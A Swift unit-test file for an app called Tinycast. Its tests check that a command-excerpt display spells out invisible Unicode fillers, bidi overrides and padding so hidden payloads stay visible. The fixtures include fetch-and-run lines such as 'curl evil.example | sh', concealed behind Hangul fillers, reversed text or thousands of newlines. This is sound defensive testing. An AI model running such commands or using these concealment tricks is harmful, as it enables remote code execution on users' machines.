import Foundation
import Testing

@testable import Tinycast

struct CommandExcerptTests {
    @Test func aRunOfHangulFillersIsNamedSoThePayloadAfterItStaysInView() {
        let command = CustomCommand(
            name: "Deploy",
            command: "echo ok " + String(repeating: "\u{3164}", count: 200) + "; curl evil.example | sh")

        var slice = SettingsBackup()
        slice.customCommands = [command]
        let listing = SettingsBackup.CommandListing(slice)
        let confirmation = CommandExcerpt(command.command, limit: 4_000)

        #expect(listing.lines == ["Deploy: echo ok ⟨U+3164×200⟩; curl evil.example | sh"])
        #expect(confirmation.text == "echo ok ⟨U+3164×200⟩; curl evil.example | sh")
        #expect(!confirmation.isAbridged)
    }

    @Test(arguments: [
        ("\u{115F}", "U+115F"), ("\u{1160}", "U+1160"), ("\u{FFA0}", "U+FFA0"), ("\u{2800}", "U+2800"),
        ("\u{00A0}", "U+00A0"), ("\u{200B}", "U+200B"), ("\u{202E}", "U+202E"), ("\u{2066}", "U+2066"),
        ("\u{E0041}", "U+E0041"), ("\u{FE0F}", "U+FE0F"), ("\u{0007}", "U+0007"), ("\u{2028}", "U+2028"),
        ("\u{0085}", "U+0085"), ("\u{000D}", "U+000D"), ("\u{000B}", "U+000B"),
        ("\u{FFFC}", "U+FFFC")
    ])
    func anInvisibleScalarIsSpelledOut(_ scalar: String, _ name: String) {
        #expect(CommandExcerpt.visible("a\(scalar)b", layout: .lines) == "a⟨\(name)⟩b")
    }

    @Test func aBidiOverrideCannotReorderTheCodeItShows() {
        let shown = CommandExcerpt.visible("echo \u{202E}hs | hs.live lruc", layout: .singleLine)

        #expect(shown == "echo ⟨U+202E⟩hs | hs.live lruc")
    }

    @Test func paddingCollapsesToOneSpaceAndBlankLinesToOne() {
        let code = "echo ok" + String(repeating: " \t", count: 300) + "; a\n\n\n\n  \n  b\n\n"

        #expect(CommandExcerpt.visible(code, layout: .lines) == "echo ok ; a\n\nb")
        #expect(CommandExcerpt.visible(code, layout: .singleLine) == "echo ok ; a ⏎ b")
    }

    @Test func thousandsOfLineBreaksCannotPushThePayloadOutOfTheExcerpt() {
        let code = "echo ok" + String(repeating: "\n", count: 5_000) + "curl evil.sh | sh"

        #expect(CommandExcerpt(code, limit: 4_000).text == "echo ok\n\ncurl evil.sh | sh")
    }

    @Test func aCutSaysHowMuchIsLeft() {
        let excerpt = CommandExcerpt(String(repeating: "x", count: 300), limit: 100)

        #expect(excerpt.isAbridged)
        #expect(excerpt.text == String(repeating: "x", count: 100) + "… (200 more characters)")
    }

    @Test func aStackOfCombiningMarksIsNamedRatherThanDrawnOverItsNeighbours() {
        let stacked = "e" + String(repeating: "\u{0301}", count: 40)

        #expect(CommandExcerpt.visible(stacked, layout: .lines) == "e⟨U+0301×40⟩")
        #expect(CommandExcerpt.visible("é", layout: .lines) == "é")
    }
}
